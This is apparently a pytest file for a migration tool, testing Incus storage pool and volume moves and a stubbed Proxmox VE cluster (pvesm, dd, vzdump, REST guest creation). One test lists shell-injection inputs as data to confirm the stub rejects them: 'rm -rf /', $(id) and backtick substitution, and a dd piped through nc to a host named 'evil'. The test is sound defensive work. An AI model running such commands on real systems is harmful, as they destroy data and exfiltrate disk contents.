    inst = _stop(a, 'web1')
    a.op_duration = 0.0
    op = _done(c, c.post(instance_path('web1'), {'pool': 'l0pool'}))
    assert (op['status'], op['metadata']) == ('Success', POOL_MOVE_DONE), op
    assert inst['devices']['root'] == {'path': '/', 'pool': 'l0pool', 'type': 'disk'}


def test_a_standalone_spool_takes_no_pool_numbers_it_would_not_keep(two):
    with pytest.raises(ValueError, match='per member'):
        two.b.set_spool(two.b.self_member, free=1, backups_volume='local/backups')


@pytest.mark.parametrize('pool, want', [('local', SAME_POOL), ('nope', "Can't find a storage pool 'nope' for the "
                                                                     "instance to use")])
def test_a_pool_move_to_the_same_or_an_unknown_pool_fails_the_operation(two, pool, want):
    a, c = two.a, two.ca
    _stop(a, 'web1')
    op = _done(c, c.post(instance_path('web1'), {'migration': True, 'pool': pool}))
    assert (op['status'], op['err']) == ('Failure', want)


def test_a_pool_move_with_a_member_change_keeps_the_backup_refusal(two):
    a, c = two.a, two.ca
    _pool(a)
    _stop(a, 'web1')
    a.add_backup('web1')
    assert _err(lambda: c.post(instance_path('web1'), {'migration': True, 'pool': 'l0pool'}, target='incus-2')) == \
        (400, BACKUPS_BLOCK_MOVE)


def test_a_volume_a_running_guest_has_answers_500_and_a_stopped_one_follows_the_move(two):
    a, c = two.a, two.ca
    _pool(a)
    a.add_volume('local', 'l0vol', config={'size': '64MiB'}, location='incus-1')
    web = a.instance('web1')
    web['devices']['v'] = {'type': 'disk', 'pool': 'local', 'source': 'l0vol', 'path': '/mnt/v'}
    path = api_path('storage-pools', 'local', 'volumes', 'custom', 'l0vol')
    assert _err(lambda: c.post(path, {'name': 'l0vol', 'pool': 'l0pool'}, target='incus-1')) == (500, VOLUME_IN_USE)
    _stop(a, 'web1')
    r = c.post(path, {'name': 'l0vol', 'pool': 'l0pool'}, target='incus-1')
    assert (r.metadata['description'], r.metadata['resources']) == ('Moving storage volume', {})
    assert _done(c, r)['status'] == 'Success'
    assert web['devices']['v'] == {'type': 'disk', 'pool': 'l0pool', 'source': 'l0vol', 'path': '/mnt/v'}
    assert _err(lambda: c.post(path, {'name': 'l0vol', 'pool': 'l0pool'}, target='incus-1')) == (409, VOLUME_EXISTS)


def test_a_volume_the_pool_lacks_is_404_and_a_rename_is_201(two):
    b, c = two.b, two.cb
    _pool(b)
    b.add_volume('local', 'v1', config={'size': '8MiB'})
    assert _err(lambda: c.post(api_path('storage-pools', 'l0pool', 'volumes', 'custom', 'v1'),
                               {'name': 'v1', 'pool': 'local'})) == (409, VOLUME_EXISTS)
    assert _err(lambda: c.post(api_path('storage-pools', 'l0pool', 'volumes', 'custom', 'v1'),
                               {'name': 'v1', 'pool': 'l0pool-x'})) == (404, 'Storage pool not found')
    b.add_volume('l0pool', 'other')
    assert _err(lambda: c.post(api_path('storage-pools', 'local', 'volumes', 'custom', 'nope'),
                               {'name': 'nope', 'pool': 'l0pool'})) == (404, VOLUME_NOT_IN_POOL)
    r = c.request('POST', api_path('storage-pools', 'local', 'volumes', 'custom', 'v1'), body={'name': 'v2'})
    assert (r.http_status, r.kind) == (201, 'sync')
    assert any(v['name'] == 'v2' for v in b.volumes.values())


# ---------------------------------------------------------------------------
# the Proxmox VE side
# ---------------------------------------------------------------------------

@pytest.fixture
def pve(tmp_path):
    return PveCluster(workdir=tmp_path / 'pve')


def _sh(pve, node, cmd, data=None):
    ssh = pve.connect_ssh(pve.configured_host(node))
    stdin, out, err = ssh.exec_command(cmd)
    if data is not None:
        for i in range(0, len(data), 65536):
            stdin.write(data[i:i + 65536])
        stdin.channel.shutdown_write()
    body = out.read()
    return out.channel.recv_exit_status(), body, err.read().decode()


def test_pvesm_alloc_path_free_and_dd_both_ways(pve):
    rc, out, _ = _sh(pve, 'pve2', "pvesm alloc local-lvm 104 '' 2048 --format raw")
    assert rc == 0 and out.decode().strip() == "successfully created 'local-lvm:vm-104-disk-0'"
    rc, out, _ = _sh(pve, 'pve2', 'pvesm path local-lvm:vm-104-disk-0')
    path = out.decode().strip()
    assert (rc, path) == (0, '/dev/pve/vm-104-disk-0')
    data = os.urandom(MIB) + b'end'
    rc, _, err = _sh(pve, 'pve2', f'dd of={shlex.quote(path)} bs=4M conv=notrunc,fdatasync status=none', data)
    assert (rc, err) == (0, '')
    rc, back, _ = _sh(pve, 'pve2', f'dd {shlex.quote("if=" + path)} bs=4M status=none')
    assert back[:len(data)] == data and len(back) == 2048 * 1024
    assert pve.runs[-1].argv == ['dd', f'if={path}', 'bs=4M', 'status=none']
    assert _sh(pve, 'pve2', 'pvesm free local-lvm:vm-104-disk-0')[0] == 0
    assert _sh(pve, 'pve2', 'pvesm free local-lvm:vm-104-disk-0')[0] == 255
    assert _sh(pve, 'pve3', 'pvesm path local-lvm:vm-104-disk-0')[0] == 255      # each node its own volumes


def test_dd_past_the_end_of_a_volume_is_no_space_left(pve):
    vol = pve.alloc('pve2', 'local-lvm', 105, 4096)
    path = pve.volumes[('pve2', vol)]['path']
    rc, _, err = _sh(pve, 'pve2', f'dd of={path} bs=4M status=none', b'x' * 5000)
    assert rc == 1 and err == f"dd: error writing '{path}': No space left on device\n"


@pytest.mark.parametrize('cmd', [
    'pvesm path local-lvm:vm-1-disk-0; rm -rf /',
    'pvesm path "local-lvm:$(id)"',
    'dd if=/dev/pve/x | nc evil 1',
    'pvesm path `id`',
])
def test_the_node_stub_runs_one_program_not_a_shell_line(pve, cmd):
    rc, _, err = _sh(pve, 'pve2', cmd)
    assert rc == 2 and 'not a shell line' in err
    assert shell_problem(f"pvesm path {shlex.quote('x;$(id)`y`')}") is None


@pytest.mark.parametrize('shifted', [False, True])
def test_vzdump_to_stdout_is_a_tar_of_the_ct_with_its_own_ids_or_host_ids(pve, shifted):
    pve.add_ct(200, rootfs=[entry('etc', 'dir'), entry('etc/shadow', data=b's', gid=42),
                            entry('srv', 'dir', uid=998, gid=998)])
    pve.vzdump_shifted = shifted
    rc, out, _ = _sh(pve, 'pve2', 'vzdump 200 --mode stop --compress 0 --stdout --quiet 1')
    assert rc == 0
    with tarfile.open(fileobj=io.BytesIO(out), mode='r|') as tar:
        rows = [(ti.name, ti.uid, ti.gid) for ti in tar]
    base = 100000 if shifted else 0
    assert rows[0][0] == './etc/vzdump/pct.conf'
    assert ('./etc/shadow', base, base + 42) in rows and ('./srv', base + 998, base + 998) in rows


def test_qm_and_pct_over_rest(pve):
    pve.add_vm(100, disk=Block(MIB, seed=b'v'), bios='ovmf')
    url = f'https://{pve.host}:{pve.api_port}/api2/json'
    assert int(pve._api_get(f'{url}/cluster/nextid').json()['data']) == 101
    vol = pve.alloc('pve3', 'local-lvm', 101, MIB)
    r = pve._api_post(f'{url}/nodes/pve3/qemu', data={'vmid': 101, 'name': 'moved', 'memory': 512, 'scsi0': vol,
                                                     'efidisk0': 'local-lvm:1,efitype=4m,pre-enrolled-keys=0'})
    assert r.status_code == 200 and r.json()['data'].startswith('UPID:pve3:')
    assert pve._wait_for_task('pve3', r.json()['data'])
    cfg = pve.get_vm_config('pve3', 101, 'qemu')['config']['raw']
    assert cfg['scsi0'].startswith(vol) and cfg['efidisk0'].startswith('local-lvm:vm-101-disk-1') and cfg['smbios1']
    assert pve._api_post(f'{url}/nodes/pve3/qemu', data={'vmid': 101}).status_code == 500
    pve._api_post(f'{url}/nodes/pve3/qemu/101/status/start')
    assert pve._api_get(f'{url}/nodes/pve3/qemu/101/status/current').json()['data']['status'] == 'running'
    assert pve._api_delete(f'{url}/nodes/pve3/qemu/101').status_code == 500          # running
    raw = io.BytesIO()
    tarlib.vzdump_tar(raw, [entry('etc', 'dir'), entry('etc/hostname', data=b'c\n')], shifted=True)
    tmpl = pve.add_template('pve3', 'xhm-1.tar', raw.getvalue())
    r = pve._api_post(f'{url}/nodes/pve3/lxc', data={'vmid': 102, 'ostemplate': tmpl, 'unprivileged': 1,
                                                    'rootfs': 'local-lvm:1', 'hostname': 'c'})
    assert r.status_code == 200
    ct = pve.guests[102]
    assert ct['ids_out_of_range'] and {e['uid'] for e in ct['rootfs'] if not e['name'].startswith('etc/vzdump')} == \
        {65534}
    assert pve._api_post(f'{url}/nodes/pve3/lxc', data={'vmid': 103, 'ostemplate': 'local:vztmpl/none.tar',
                                                       'rootfs': 'local-lvm:1'}).status_code == 500
    assert _sh(pve, 'pve3', f'pvesm free {tmpl}')[0] == 0 and pve.file_of('pve3', '/var/lib/vz/template/cache/'
                                                                                  'xhm-1.tar') is None
    rc, _, _ = _sh(pve, 'pve3', 'dd of=/var/lib/vz/template/cache/xhm-2.tar bs=4M status=none', b'tar bytes')
    assert rc == 0 and open(pve.file_of('pve3', '/var/lib/vz/template/cache/xhm-2.tar'), 'rb').read() == b'tar bytes'


def test_the_stub_plugs_into_the_seams_of_the_xhm_legs(pve, monkeypatch):
    import pegaprox.core.xhm as xhm
    pve.patch(monkeypatch, xhm)
    ssh = xhm._connect_ssh(xhm._resolve_pve_node_ip(pve, 'pve2'), 'root', 'pw', port=22, cluster_id=pve.id)
    vol, why = xhm._alloc_raw_volume(ssh, 'local-lvm', 300, 3 * MIB + 1)
    assert (vol, why) == ('local-lvm:vm-300-disk-0', '')
    assert pve.volumes[('pve2', vol)]['size'] == 3 * MIB + 1024
    assert xhm._next_pve_vmid(pve) == 100
    assert xhm._free_partial(ssh, vol) == '' and ('pve2', vol) not in pve.volumes
    assert xhm._free_partial(ssh, vol) != ''
    rc, out, _ = xhm._pve_node_exec(pve, 'pve2', f'pvesm path {shlex.quote("local:vztmpl/a.tar")}')
    assert (rc, out.strip()) == (0, '/var/lib/vz/template/cache/a.tar')
    pve.add_vm(301, status='running')
    assert xhm._pve_target_runs(pve, 'pve2', 301, wait=0)
